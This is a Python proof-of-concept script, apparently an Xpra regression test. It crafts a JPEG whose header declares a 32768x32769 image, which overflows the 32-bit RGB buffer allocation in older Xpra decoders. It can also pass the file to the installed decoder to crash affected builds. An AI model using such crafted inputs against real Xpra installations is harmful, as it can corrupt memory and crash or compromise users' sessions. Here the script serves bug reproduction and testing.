#!/usr/bin/env python3
"""Generate a JPEG that exercises the pre-9c910cdfde RGB allocation overflow.

Usage:
    python3 tests/xpra/codecs/jpeg_dimension_overflow_repro.py /tmp/xpra-jpeg-overflow.jpg
    python3 tests/xpra/codecs/jpeg_dimension_overflow_repro.py /tmp/xpra-jpeg-overflow.jpg --decode

The second command calls the installed Xpra JPEG decoder and can crash an
affected build. Run it in a disposable subprocess, preferably with ASan.
"""

import argparse
from io import BytesIO
from pathlib import Path

from PIL import Image


WIDTH = 32768
SOURCE_HEIGHT = 16
DECLARED_HEIGHT = 32769


def make_jpeg() -> bytes:
    image = Image.new("RGB", (WIDTH, SOURCE_HEIGHT), (12, 34, 56))
    output = BytesIO()
    image.save(output, format="JPEG", quality=75, subsampling=0)
    data = bytearray(output.getvalue())
    offset = 2
    while offset < len(data):
        if data[offset] != 0xFF:
            raise ValueError(f"expected JPEG marker at offset {offset}")
        while data[offset] == 0xFF:
            offset += 1
        marker = data[offset]
        offset += 1
        if marker == 0xDA:
            break
        length = int.from_bytes(data[offset:offset + 2], "big")
        if marker in (0xC0, 0xC1, 0xC2):
            height = int.from_bytes(data[offset + 3:offset + 5], "big")
            width = int.from_bytes(data[offset + 5:offset + 7], "big")
            if (width, height) != (WIDTH, SOURCE_HEIGHT):
                raise ValueError(f"unexpected JPEG dimensions: {width}x{height}")
            data[offset + 3:offset + 5] = DECLARED_HEIGHT.to_bytes(2, "big")
            return bytes(data)
        offset += length
    raise ValueError("JPEG has no supported SOF marker")


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("output", type=Path, help="path for the crafted JPEG")
    parser.add_argument("--decode", action="store_true", help="call the installed Xpra RGB decoder (may crash affected builds)")
    args = parser.parse_args()
    data = make_jpeg()
    args.output.write_bytes(data)
    stride = WIDTH * 4
    actual_size = stride * DECLARED_HEIGHT
    old_size = actual_size & 0xFFFFFFFF
    print(f"wrote {len(data)} bytes to {args.output}", flush=True)
    print(f"declared image: {WIDTH}x{DECLARED_HEIGHT}; old allocation: {old_size}; required RGBX bytes: {actual_size}", flush=True)
    if args.decode:
        from xpra.codecs.jpeg.decoder import decompress_to_rgb
        from xpra.util.objects import typedict

        decompress_to_rgb(data, typedict())


if __name__ == "__main__":
    main()
